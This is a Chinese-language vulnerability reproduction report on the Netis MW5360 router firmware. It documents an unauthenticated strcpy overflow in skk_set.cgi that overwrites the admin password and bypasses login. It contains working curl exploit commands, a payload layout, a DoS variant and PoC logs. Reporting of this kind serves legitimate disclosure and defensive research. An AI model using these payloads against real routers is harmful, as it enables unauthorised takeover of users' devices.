# VULN-mw5360-100-oobw-settbl-type2-mib —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set type-2 字段 strcpy 写穿共享 MIB、覆盖管理员口令实现登录绕过（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/skk_set.cgi` →
  `skk_set` 0x419790 → `loop_set` 0x4193b4 → `setTblList` 0x41653c → `loop_setTbl` 0x41552c
  的 **type 2 分支 0x415ee0**：

  ```
  00415ee0..0x415efc   t8 = desc_table + idx*0x44; t8 = desc->offset (0x30);
                       t8 = pMib + t8                       ; 目标 = pMib + offset
  00415f04  move $a0, $t8
  00415f08  lw   $a1, 0x34($fp)        ; 原始表单值（type 2 不做 base64 解码）
  00415f0c  jal  strcpy@plt (0x429a50)
  ```

  整条分支**没有对 descriptor->size（+0x38）做任何长度检查**，也不截断；同函数 type 16
  分支末尾的 `strcpy(pMib + offset, $fp+0x40)`（0x416064）同样无长度检查。攻击者只要在
  `skk_set.cgi` 请求里带一个 type 2 字段的超长值，就会把 pMib 中该字段**后面的所有
  MIB 字段**依次改成自己给的字节。
- 类型：**未认证共享 MIB 越界写**（CWE-787 越界写 / CWE-121 栈缓冲溢出同族，本处落在共享
  MIB 数据段）→ 覆盖管理员口令字段 → 认证绕过。
- 关键字段与偏移（libapmib.so 的 0x44 字节 MIB 描述符表 @0x49bcc，name@+4、type@+0x2c、
  offset@+0x30、size@+0x38）：

  | 字段 | oid | type | offset | size |
  |---|---|---|---|---|
  | deviceName | 0x158 | 2 | 0x1b | 0x41 (65) |
  | username | 0x15d | 16 | 0xc1 | 0x20 (32) |
  | password | 0x15e | 16 | 0xe1 | 0x40 (64) |

- 触发（未认证，全程不带 Cookie）：`POST /cgi-bin/skk_set.cgi`，
  `mode_name=skk_set&time_set=1&wl_link=0&deviceName=<'A'*198 + "PWNED">`
  （`time_set` 是 `CGI_SET_FUNC_MAP` 0x43b2a0 的 key，进入 `loop_set` → `setTblList` →
  `loop_setTbl`，遍历 mib_table 的全部 194 个描述符）。
  `deviceName` 起点 0x1b、`password` 起点 0xe1，距离 `0xe1 - 0x1b = 0xc6 = 198`；
  strcpy 把 198 个 'A' 写满 0x1b..0xe0（modelName、venderName、domainName、firstSetup、
  username 等一并被改），随后 "PWNED" + NUL 落在 0xe1..0xe6，把管理员口令字段改成 "PWNED"。
- 端到端验证：`login.cgi`（0x421858）对表单 `password` 做 Base64decode 后与
  `apmib_get(0x15e)`（即 password 字段）strcmp。
  - 触发前 `password=base64("PWNED")` → `["21"]`（拒绝）；触发后 → `["SUCCESS", "<31 字符 session>"]`；
  - 拿该 session 作 `Cookie: session=<token>` 再查 `skk_get.cgi routerState`，`login_flag` 由
    `"0"` 变为 `"1"`（取得管理员会话）；错误口令仍 `["21"]`。
- 同一根因的第二种可观察后果（同一条 strcpy 无界写）：`backupImei`（offset 0xa86d）给 2000
  字节的值时，写入越过 0xb000 的 SysV MIB 共享段末端 → CGI SIGSEGV（boa.log 出现
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`），并留下全局锁使下一条 skk_set 返回
  `["LOCK"]`。这是同一根因的 DoS 表现，未单独登记。
- 与同固件其他条目的区别：
  - **不是 VULN-mw5360-11（unauth-passwd-change）**：VULN-11 是 `passwd_set=passwd_set` 这个
    业务 action 的逻辑缺陷（直接改口令）；本条是 `loop_setTbl` type-2 分支的**内存越界写**
    （CWE-787），走 `deviceName` 字段，通过 `strcpy` 写穿 198 字节到 password 字段，与
    `passwd_set` action 无关。即便没有 `passwd_set` 这个 setter，本条仍成立。
  - **不是 VULN-mw5360-51..58**：那 8 条是 type 16 分支里 `Base64decode` 写爆
    `$fp+0x40` 的 **0x100 栈缓冲**（溢出在栈上，404 字节解码覆盖 `$ra`）；本条溢出发生在
    **pMib 共享 MIB 数据段**（199 字节起就写穿到下一个字段），既不需要 base64，也不涉及栈。
  - **不是 VULN-mw5360-59**（type 6 分支 strcpy 到 `$fp+0x40` 栈缓冲，404 字节）。
  - **不是 VULN-mw5360-72/70/71**（type-16 Base64decode 栈溢出 → saved $ra/gadget RCE）。
  - **不是 VULN-mw5360-50**（`loop_setTbl` 列表分支 `id` 索引未校验的越界写）；本条的
    `id` 索引审计没有参与，输入是 type-2 字段的字符串值。
  - **与 VULN-mw5360-42 的关系（同一 type-2 分支、不同字段、升级后的后果）**：VULN-42 已在
    同一 type-2 分支（0x415ee0）用 `ntpServIp`（offset 0x11f8）证过「越界写相邻 MIB 字段」
    （CVSS 7.5；只到配置字段改写 + DoS，报告明说「未测到代码执行/未按 C/I 取更高分」）。
    本条把同一根因落到不同字段 `deviceName`（0x1b），并第一次动态证明它升级为
    **管理员口令字段覆盖 → login 绕过（login_flag=1 的管理员会话）**，因此按实际影响定级
    9.8——与 VULN-mw5360-72（把 VULN-41 的 type-16 溢出从 DoS 升级为 RCE）的登记方式一致。
    如按根因归并，本条可作为 VULN-42 的影响升级证据并入。
- 证据（本目录）：
  - `evidence/VULN-mw5360-100-oobw-settbl-type2-mib.pcap` —— **208 帧**真实抓包，
    119288 字节，sha256 `f7460000c9b02668ded3c75677c5cd2769894b8470f4ffe47d30cefb5fd95b53`
  - `poc/vuln-mw5360-100-oobw-settbl-type2-mib.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8（Critical）**
（网络可达、无需认证、无需交互；未认证单请求把管理员口令改成自选值并以之登录成功
（`login_flag=1` 的管理员会话），与 VULN-mw5360-11 的计分口径一致（C:H/I:H/A:H）。
另一实测表现「越过 MIB 共享段末端 → SIGSEGV」为同一根因的 A:H 补充。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`skk_get.cgi routerState`（无 Cookie）返回 `"login_flag":"0"`；
  `skk_set.cgi`（`IGD_CGI_FUN_MAP` 0x43a8c0 中 flags=1）在出厂默认 MIB 状态下被
  `IGD_GetCgiHandler` 0x407900 的旁路放行（与本固件其余所有未认证条目同一前提）。
- 必须是**全新容器（出厂默认态）**：口令字段默认是空串，PoC 的对照才成立（触发前
  `login.cgi password=base64("PWNED")` 返回 `["21"]`、`login_flag=0`）。
  PoC 自身不做任何容器内文件改动，也不依赖 `docker exec`（全部经 HTTP 观测）。
- 只测了 `deviceName` 字段（PoC 主流程）和 `domainName`（`'B'*69+"PWNED"`，0x9c→0xe1
  同样命中 password；手工确认 login 成功）；其余 type-2 字段（`ntpServIp`、`pingWdogIp`、
  `usb3gPassword`、`usb3gPinCode`、`usb3gApn`、`usb3gDialNum`、`usb3gPDPType`、`usb3gplmn`、
  `usb3gBandStr`、`backupImei`、`modelName`、`venderName`）只做过静态/抽样核对，未逐个
  端到端登录验证。
- 只验证了「覆盖 password 字段并登录」与「backupImei 2000 字节越过 MIB 段末端 → SIGSEGV」
  两种后果；写穿到其它字段（如 `firstSetup`、`wan`/`wlan` 列表）后可能产生的其他影响未测，
  也没有尝试从 MIB 数据越界写升级到 RCE（MIB 是数据段，不含代码指针）。
- 实验在 qemu-mipsel-static 的 lab 镜像内完成，未在真机复测；`password` 字段的 size 0x40 仅
  是 descriptor 里的记录值（越界写并不检查它）。deviceName 在界内（9 字节）与越界
  （203 字节）都只返回 `["SUCCESS"]`、不崩 CGI。
- 缺陷「没有对 descriptor->size 做长度检查」也存在于 type 16 分支的 `strcpy` 尾段
  （无界写 pMib），本条以 type 2 字段为主证据，未为 type 16 的 MIB 段溢出另立条目。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE，qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_w7t <镜像>`（只发布 80/tcp；本次验证
  `0.0.0.0:56750->80/tcp`，由 `docker port` 现查）
- 抓包：宿主机 `lo0`，filter `tcp port 56750`；PoC 走 127.0.0.1 且禁用 HTTP 代理
- 观测：纯 HTTP 响应（`skk_get.cgi routerState` 的 `login_flag`/`username`/`modelName`/
  `domainName` 与 `login.cgi` 的 `["SUCCESS", "<session>"]`）；崩溃后果额外用
  `docker exec ... cat /var/log/boa.log` 手工确认（不在 PoC 断言内）

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7t "$IMG"
PORT=$(docker port mw5360_w7t 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 抓包 + 严格验证（本次 pcap 即由此产生）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-100-oobw-settbl-type2-mib.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-100-oobw-settbl-type2-mib \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 3) 换新容器 + 同 nonce 回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-100-oobw-settbl-type2-mib.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-100-oobw-settbl-type2-mib \
    --nonce RV-b99fea51e6671fdfb16e38f5 --update-manifest
```

手工最小复现（curl，两条即可看到口令被改）：

```bash
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&wl_link=0&deviceName=$(python3 -c "print('A'*198+'PWNED')")"
# -> ["SUCCESS"]
P=$(python3 -c "import base64;print(base64.b64encode(b'PWNED').decode())")
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/login.cgi" \
  --data-binary "password=$P"
# -> ["SUCCESS", "<31 字符 session>"]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-100-oobw-settbl-type2-mib.pcap`；帧数 **208**；
  119288 字节；sha256 `f7460000c9b02668ded3c75677c5cd2769894b8470f4ffe47d30cefb5fd95b53`
- nonce：`RV-b99fea51e6671fdfb16e38f5`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现
  **11** 次 = 本次 11 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包内容：11 个请求依次为——baseline routerState、baseline login(PWNED)、baseline 回读、
  control deviceName、control 回读、control login(PWNED)、**trigger deviceName 溢出**、
  触发后回读、**触发后 login(PWNED)**、login(WRONGPW)、带 Cookie 的 routerState。

### 5.2 关键响应 / 日志

PoC 逐项 `[PASS]` 行（取自一次全新容器上的手动运行；检查项与 repro-verify 验证运行一致，
手动运行 nonce 为占位串）：

```
target=http://127.0.0.1:56746 nonce=RV-testwave7t
[PASS] baseline: skk_get routerState (no Cookie) login_flag=0: HTTP 200 login_flag=0
[PASS] baseline: login.cgi password=base64('PWNED') -> ["21"] (rejected): HTTP 200 body='["21"]'
[PASS] baseline: routerState username='' and modelName='MW5360': username='' modelName='MW5360'
[PASS] control: deviceName='MW5360CTL' (in bounds, 9<65) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: routerState deviceName changed, modelName='MW5360', username='': deviceName='MW5360CTL' modelName='MW5360' username=''
[PASS] control: after in-bounds write login.cgi password='PWNED' still ["21"]: HTTP 200 body='["21"]'
[PASS] trigger: deviceName=A*198+'PWNED' -> HTTP 200 ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] readback: routerState adjacent fields overwritten (username not empty, modelName/venderName start with A, domainName ends with PWNED): username='QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB'.. modelName='AAAAAAAAAAAA' venderName='AAAAAAAA' domainName='AAAAAAAPWNED' username_dec='AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAPWNED'
[PASS] trigger: login.cgi password=base64('PWNED') -> ["SUCCESS", <31-char session>]: HTTP 200 body='["SUCCESS", "6GTK41ps5cpEUBHQavqBqwuJswRShAZ"]'
[PASS] trigger: login.cgi with a different password still ["21"]: HTTP 200 body='["21"]'
[PASS] session: skk_get routerState with Cookie session=<token> login_flag=1: login_flag=1
REPRO_VERDICT: PASS ...
```

说明：`username` 回读值 `QUFB...UFdORUQ=` 是 base64(32 个 'A' + "PWNED")——0xc1..0xe0（username
字段）被 'A' 填满，紧邻其后的 0xe1 起是 "PWNED"（password 字段），getter 把这段连续字节
当作字符串读回，正说明 `strcpy` 从 deviceName 一路写穿到 password。

同一根因的 DoS 面（手工确认，未编入 PoC 断言）：在另起的全新容器里
`time_set=1&backupImei='A'*2000`（0xa86d + 2000 = 0xb03d，越过 0xb000 的 MIB 段末端）之后，
`/var/log/boa.log` 出现 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，下一条 `skk_set.cgi`
返回 `["LOCK"]`。

### 5.3 静态依据

- `loop_setTbl` 0x41552c：帧 0x1d8，`$fp+0x40` 0x100 缓冲；type 字段 +0x2c，分派表 0x427ac8
  （index 2 → 0x415ee0）。
- 0x415ee0 开始：`lw $t8,0x20($fp)`（描述符下标）→ 取 `desc->offset`（+0x30）→
  `pMib + offset` → `strcpy(a0=target, a1=0x34($fp))`；全流程无 `desc->size`（+0x38）比较。
- 描述符表：libapmib.so 0x49bcc 起 0x44 字节记录：`deviceName` 0x158/type 2/off 0x1b/size 0x41，
  `username` 0x15d/type 16/off 0xc1/size 0x20，`password` 0x15e/type 16/off 0xe1/size 0x40。
- `login` 0x421858：`get_form_value("password")` → `Base64decode` → `apmib_get(0x15e)` →
  `strcmp` → 相等则 `set_login_time` 0x421680 → 应答 `["SUCCESS", "<session>"]`。
- 会话：`check_login` 0x4214fc / `get_session` 用 `Cookie: session=<token>`；`skk_get` 的
  `routerState` 中 `login_flag` 为 1。

## 6. 对照表

| 步骤 | 请求 | 响应 | 说明 |
|---|---|---|---|
| baseline | GET routerState (无 Cookie) | `login_flag:"0"` | 未认证上下文 |
| baseline | POST login password=base64(PWNED) | `["21"]` | 触发前口令不是 PWNED |
| control | POST skk_set time_set=1 deviceName=MW5360CTL (9 字节) | `["SUCCESS"]` | 界内写不破坏邻居 |
| control | GET routerState | modelName 仍 `MW5360`、username 仍空 | 邻居未被改 |
| control | POST login password=base64(PWNED) | `["21"]` | 仍被拒 |
| trigger | POST skk_set time_set=1 deviceName='A'*198+'PWNED' | `["SUCCESS"]` | 198 字节到 0xe1 |
| readback | GET routerState | modelName/venderName 变 `AAAA..`，domainName 以 PWNED 结尾，username=`QUFB..UFdORUQ=` | 邻接字段被写穿 |
| trigger | POST login password=base64(PWNED) | `["SUCCESS", "<31 字符 session>"]` | 口令已被改成 PWNED |
| trigger | POST login password=base64(WRONGPW) | `["21"]` | 非万能放行 |
| session | GET routerState + Cookie session=<token> | `login_flag:"1"` | 管理员会话成立 |

## 7. 没测 / 边界

- 未在真机上复测；只在本 lab 镜像（qemu-mipsel-static 11.1.2）里验证。
- 未穷举所有 type-2 字段（deviceName 主验证，domainName 手工验证；其余 12 个字段
  只做了静态枚举），也未测写穿到 `wlan`/`wan` 列表记录或 `firstSetup` 等字段的后续影响。
- MIB 越界写只到数据段；未尝试（也未声称）用它在内存里改写代码指针或达成 RCE。
  崩溃表现（越过 0xb000 共享段末端 → SIGSEGV）是同一根因的旁证，未单列条目。
- 未测「口令改成非空值后，设备其它功能（重启、前端 UI）」是否受 'A' 覆盖字段影响；
  触发后 modelName/venderName/domainName/firstSetup 等都被改成 'A'，这些副作用未做
  进一步影响评估；PoC 每次验证都用全新容器。
- 前置条件与所有未认证条目相同：出厂默认 MIB 状态下 `skk_set.cgi` 被旁路放行
  （`login_flag=0`）；在 `*(pMib+0xbe)==1` 且 `*(pMib+0xe1)!=0` 的锁定态下该入口是否仍
  可达未测（VULN-11 报告同样注明了这一点）。

## 8. 参考（静态地址）

- `/bin/netis.cgi`（netis.cgi.mips，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`）：
  `skk_set` 0x419790、`loop_set` 0x4193b4、`setTblList` 0x41653c、`loop_setTbl` 0x41552c、
  type 2 分支 0x415ee0、type 16 分支 0x416020（尾段 `strcpy` 0x416064）、`strcpy@plt` 0x429a50、
  `login` 0x421858、`set_login_time` 0x421680、`check_login` 0x4214fc、jump table 0x427ac8、
  `CGI_SET_FUNC_MAP` 0x43b2a0、`IGD_CGI_FUN_MAP` 0x43a8c0、`IGD_GetCgiHandler` 0x407900。
- `libapmib.so`：MIB 描述符表 0x49bcc（0x44 字节/条：name@+4、type@+0x2c、offset@+0x30、
  size@+0x38、stride@+0x3a）、`apmib_get`（0x15e）。
- 同固件相关条目（区别见 §1）：VULN-mw5360-11（passwd_set 未授权改密）、
  VULN-mw5360-42（同一 type-2 分支，ntpServIp 越界写，7.5）、
  VULN-mw5360-50（loop_setTbl 列表 id 越界写）、VULN-mw5360-51..58（type 16 Base64decode
  栈溢出）、VULN-mw5360-59（type 6 栈溢出）、VULN-mw5360-72（type 16 栈溢出 RCE）。
